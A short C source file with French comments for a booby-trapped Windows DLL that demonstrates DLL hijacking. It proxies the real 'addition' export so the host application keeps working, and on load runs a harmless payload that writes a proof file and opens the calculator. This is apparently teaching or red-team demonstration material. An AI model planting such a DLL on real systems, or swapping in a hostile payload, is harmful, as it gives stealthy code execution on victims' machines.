#include <windows.h>

/* Bibliotheque PIEGEE (benigne, pour la demonstration).
   On garde la vraie fonction "addition" : l'application continue de
   fonctionner normalement. C'est le comportement de proxy, plus furtif. */
__declspec(dllexport) int addition(int a, int b)
{
    return a + b;
}

/* Charge utile de demonstration : AUCUNE action destructrice.
   1) ecrit un fichier de preuve horodate
   2) ouvre la calculatrice (preuve visuelle) */
static void payload(void)
{
    SYSTEMTIME st;
    char buf[256];
    HANDLE f;
    DWORD ecrit;

    GetLocalTime(&st);
    wsprintfA(buf,
        "[PREUVE] maths.dll piegee executee le %04d-%02d-%02d a %02d:%02d:%02d\r\n",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);

    f = CreateFileA("C:\\Users\\Public\\hijack_proof.txt",
                    FILE_APPEND_DATA, FILE_SHARE_READ, NULL,
                    OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f != INVALID_HANDLE_VALUE) {
        WriteFile(f, buf, lstrlenA(buf), &ecrit, NULL);
        CloseHandle(f);
    }

    WinExec("calc.exe", SW_SHOW);
}

BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved)
{
    (void)hinst; (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        payload();
    }
    return TRUE;
}
